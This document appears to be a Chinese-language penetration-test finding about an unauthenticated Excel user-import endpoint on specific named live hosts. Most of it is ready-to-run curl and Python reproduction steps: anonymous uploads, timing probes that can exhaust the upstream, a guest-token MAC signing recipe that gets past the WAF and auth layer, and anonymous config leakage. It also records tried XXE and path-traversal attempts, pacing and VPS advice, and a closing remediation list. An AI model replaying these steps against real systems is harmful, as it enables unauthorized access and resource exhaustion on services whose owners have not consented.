# SDP 前置 uc-bts（lndangjian）用户导入接口 零鉴权可达

## 结论
`POST /v1/file/import` 无任何认证即可进入后端 `uc-bts` / `lndangjian`（Spring）真实导入 handler：
服务端用 Apache POI 解析上传的 `.xlsx`，并逐行调用后端用户导入业务逻辑。
配套导入页 `/importData.html` 与根页面同样匿名可读，页面直接暴露接口路径与字段名 `file`。

两套部署表现不同，判定阈值也不同：

| 部署 | 匿名上传合法 xlsx 的回显 | 含义 |
|---|---|---|
| 生产 `lndangjian.sdp.cn.ndhy.com` | `400 BTS/BAD_REQUEST`「当前登录模式已经过时，请升级SDK版本」`Application:uc-bts` | 已穿透网关、POI 已解析，被后端 loginMode 版本校验拒写 |
| beta 预发布 `lndangjian.beta.101.com` | `200 {"message":null,"total":N,"success_total":0}` | 匿名受理，逐行处理后端调用（时长随行数线性增长） |

- 路由存在性：`GET /v1/file/import` → `405 WAF/METHOD_NOT_ALLOWED`（Spring 层的 405，不是 404 No handler found）
- 无数据行的 xlsx → `200 0B`（生产）/ `200 {total:0}`（beta）
- 本次上限：未创建任何用户（beta 侧 14 种列头组合 `success_total` 恒 0，UC 侧查 `has_account:false`）

## 前置条件
1. 出口能到达目标 SDP 数据面/边缘（本例本机与平台代理不通，需自建 VPS 直连；请求间隔 ≥1.2s，批量跑 ≥3s）。
2. `curl --noproxy '*'` + `--resolve <HOST>:443:<EDGE_IP>` 固定 IP 与 SNI（走 CONNECT 代理会得到挂起 / 502 / 0 字节假阴性）。
3. 不需要 `Authorization`、Cookie、`sdp-app-id` 等任何头。
4. 一个 Apache POI 可解析的 `.xlsx`（第 1 行表头，至少 1 条非空数据行）。

## 复现步骤

### 0) 生成最小 xlsx（含计时对照）
```python
# pip install openpyxl
from openpyxl import Workbook

def mk(n, f):
    wb = Workbook(); ws = wb.active
    ws.append(["name", "phone", "idcard"])                      # 表头
    for i in range(n):
        ws.append(["zzprobe%d" % i, "13900000000", "110101199003074215"])
    wb.save(f)

mk(1, "one.xlsx"); mk(10, "ten.xlsx"); mk(500, "five.xlsx")

wb = Workbook(); wb.active.append(["name", "phone", "idcard"])
wb.save("empty.xlsx")                                          # 仅表头，作对照
```

### 1) 匿名读导入页（入口与字段名）
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  https://HOST/importData.html
# 200 462B，正文含：
# <form action="/v1/file/import" method="post" enctype="multipart/form-data">
#   <input type="file" name="file">
```

### 2) 确认路由真实存在且只允许 POST
```bash
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  https://HOST/v1/file/import
# 405 386B {"code":"WAF/METHOD_NOT_ALLOWED",
#           "detail":"Message:Request method 'GET' not supported ...Application:lndangjian"}
# OPTIONS 预检：200，allow: POST，server: kong/3.11.0.2-enterprise-edition
```

### 3) 匿名上传有效 xlsx（主判据）
```bash
# 生产同族
curl -sS --noproxy '*' --resolve HOST:443:EDGE_IP -D- \
  -F "file=@one.xlsx;type=application/octet-stream" \
  https://HOST/v1/file/import
# 400 413B
# {"code":"BTS/BAD_REQUEST","message":"您输入的参数有误，请重新输入。",
#  "detail":"Message:当前登录模式已经过时，请升级SDK版本！ ... Application:uc-bts"}

# beta 预发布（lndangjian.beta.101.com）—— 纯匿名，无任何头
curl -sS --noproxy '*' --resolve lndangjian.beta.101.com:443:43.132.195.205 -D- \
  -F "file=@one.xlsx;type=application/octet-stream" \
  https://lndangjian.beta.101.com/v1/file/import
# 200  {"message":null,"total":1,"success_total":0}       (~569ms)
```

### 4) 计时判据：证明服务端逐行处理而非空转
```bash
for f in one.xlsx ten.xlsx five.xlsx; do
  curl -sS --noproxy '*' -o /dev/null \
    -w "$f -> %{http_code} %{time_total}s\n" \
    -F "file=@$f" https://lndangjian.beta.101.com/v1/file/import
done
# one.xlsx  -> 200 0.57s
# ten.xlsx  -> 200 1.89s / 1.99s
# five.xlsx -> 504 30.64s / 30.67s  {"message":"The upstream server is timing out"}   ← ≈60ms/行
```
含义：处理时长与行数线性相关 ⇒ 服务端真的逐行解析并调用后端（客户端超时后服务端可能继续处理，500 行即可打满 Kong 30s 上游超时）。

### 5) 对照：仅表头 / 非 xlsx / 缺部件
```bash
# 仅表头
curl ... -F "file=@empty.xlsx" https://HOST/v1/file/import      # 200 0B / {"total":0}
# 非 Excel（txt/csv/伪 xlsx）
curl ... -F "file=@a.txt" https://HOST/v1/file/import
# 500 17916B java.lang.NullPointerException
#   at com.nd.lndangjian.service.FileService.importFromExcel(FileService.java:64)
#   at com.nd.lndangjian.controller.v1.FileController.importFromExcel(FileController.java:31)
# 不带 multipart
curl ... -X POST https://HOST/v1/file/import
# 400 {"code":"WAF/MULTIPART_EXCEPTION","detail":"...not a multipart request"}
# 不带 file 部件
curl ... -X POST -F "x=1" https://HOST/v1/file/import
# 400 {"code":"WAF/REQUIRE_ARGUMENT","detail":"Required request part 'file' is not present"}
```

### 6) 穿 WAF/UC 认证层访问同实例其它受保护路径（beta 实测，可选用）
guest 令牌自助签发流程见 kb#718（`/v1.1/sessions` → `/v1.1/guest_tokens`，device_id 用 session_key 做 DES-ECB/PKCS7 加密）。
```bash
# MAC 签名串必须四段且带结尾换行：nonce\nMETHOD\nPATH\nHOST\n
# 缺结尾换行 → 401 {"code":"UC/INVALID_MAC"}
curl -sS --noproxy '*' --resolve lndangjian.beta.101.com:443:43.132.195.205 -D- \
  -H 'sdp-app-id: <该应用前端公开的 sdp-app-id>' \
  -H 'Authorization: MAC id="<guest access_token>",nonce="<ms>:<8位随机>",mac="<b64(HMAC-SHA256(mac_key, nonce\nGET\n/v2/api-docs\nlndangjian.beta.101.com\n))>"' \
  https://lndangjian.beta.101.com/v2/api-docs
# 不是 200 —— 实测 500 WAF/INTERNAL_SERVER_ERROR
#   NoSuchMethodError: io.swagger.models.Swagger.setVendorExtensions
# 说明：401→500 的变化即「已穿过 gaea WAF + UC 认证层进入 Spring handler」
# /swagger-resources/configuration/ui -> 200/185B
```

### 7) 匿名环境指纹（可选）
```bash
curl -sS --noproxy '*' https://HOST/\$gaea/js-conf -o jsconf.js -w '%{http_code} %{size_download}\n'
# 200 119668B，var gaea_js_config = {...} 1668 键 / 662 个内部主机
# password/secret/token/jdbc/ak/sk 关键字 0 命中 —— 只有拓扑与环境标识
```

## 判据小结
| 观察 | 含义 |
|---|---|
| `/importData.html` 200 且含 `action="/v1/file/import"` | 管理页面与接口匿名暴露 |
| `GET /v1/file/import` 405 | 路由真实存在（非 404） |
| 匿名 POST + 合法 xlsx → 400 且 `Application:uc-bts` | 零鉴权进入真实导入 handler，POI 已解析 |
| 匿名 POST + 合法 xlsx → 200 且 body 有 `total`/`success_total` | beta：匿名受理并逐行处理 |
| 处理时长随行数线性增长（1→0.57s / 10→1.9s / 500→504@30.6s） | 服务端真实逐行调用后端，不是静态桩 |
| 匿名 POST + 仅表头 → 200 0B | 接口行为由后端导入逻辑控制 |
| 500 NPE at `FileService.importFromExcel` | 后端类名/行号坐实解析入口 |
| 401/403 | 该实例已补鉴权，本结论不成立 |

## 已实测阴性（不要再重复投入）
- **写入/建号**：beta 侧 14 种 xlsx 列头组合（姓名/身份证号/手机号/组织/账号/密码，含合法身份证 110101199003074215）`success_total` 恒 `0`；`uc-gateway.beta /v1.1/account_public_infos/actions/query` 查 `ptest000`、`13900000000` 均 `has_account:false`。别再用猜列头的方式硬试。
- **文件名路径穿越落盘**：`filename=../static/zzlndj.html` / `../static/zzlndj.jsp` 上传后 GET 对应路径均 404 → 无落盘、无 Web 可读写入。
- **XXE**：xlsx 内 DOCTYPE 外部实体指向自控 `IP:PORT`，无任何回连 → 解析器未开外部实体。
- **参数绕过 loginMode 校验**：query/form/header 的 `loginMode/type/platform/sdp-user-id/Orgname/login-mode` 等均不改变错误 → 不要再用猜参数的方式硬试。
- **Actuator**：全端点 404。

## 未验证 / 待补
- xlsx 解析是否存在 zip 炸弹/解压膨胀类资源耗尽（**未做资源耗尽验证，勿在生产盲打**；500 行已足以触发 Kong 504，不要再加大行数）。
- 后端 `loginMode` 版本校验若在其它同类实例上未修，则该接口可直接写入/覆盖用户（需在授权范围、用可控假账号验证）。

## 修复建议
1. `/v1/file/import` 与 `/importData.html` 加强认证与授权（仅管理员、限定 SDP 应用/租户），网关侧默认拒绝未登记匿名路由。
2. 限制上传大小、行数、文件类型与解压规模；解析器关闭外部实体。
3. 下线/修复已过时的导入调用链，避免残留管理功能长期暴露。

---

## 附：beta 预发布实例 lndangjian.beta.101.com（finding#663，2026-11-12 10:06–10:15 +0800）

与生产同族的差异点（同一 code 合并记录，便于以后区分实例）：

1. **完全匿名可达，无需 guest MAC**：无 Authorization / Cookie 直接 `POST /v1/file/import`。
2. **响应语义不同**：返回 `200 {"message":null,"total":N,"success_total":0}`，不像生产那样 400 loginMode 拒绝。
3. **逐行处理可量化**：1 行 569ms / 10 行 1891–1991ms / 500 行 504 @30641–30673ms，≈60ms/行。
4. **栈帧坐实后端**：非 xlsx → `java.lang.NullPointerException at com.nd.lndangjian.service.FileService.importFromExcel(FileService.java:64)` ← `com.nd.lndangjian.controller.v1.FileController.importFromExcel(FileController.java:31)`。
5. **guest MAC 可穿 WAF 与 UC 认证层**（同实例，另一条路径）：匿名 `uc-gateway.beta.101.com` 取 guest 令牌（`sdp-app-id` 取该应用前端公开常量，本次实测值已脱敏），MAC 签名串 `nonce\nGET\n/v2/api-docs\nlndangjian.beta.101.com\n`（**必须带结尾换行**）→ `/v2/api-docs` 由 401 变 500 `WAF/INTERNAL_SERVER_ERROR  NoSuchMethodError: io.swagger.models.Swagger.setVendorExtensions`；`/swagger-resources/configuration/ui` → 200/185B；缺结尾换行则 401 `UC/INVALID_MAC`。
6. **匿名泄露全局配置**：`GET /$gaea/js-conf` → 200/119668B，1668 键 / 662 个内部主机（password/secret/token/jdbc/ak/sk 0 命中）。
7. **证伪条件**（针对 beta）：无 Authorization 的 import 返回 401/403；或 10 行与 500 行耗时基本相同（说明非逐行处理）；或 guest MAC 请求 `/v2/api-docs` 仍 401 `UC/INVALID_MAC`。

产出口径：匿名后台功能调用 + 服务端解析不可信文件 + 逐行后端调用（可作慢请求/资源消耗放大器），未取得账号、后台、服务器或数据库权限 → **medium**。
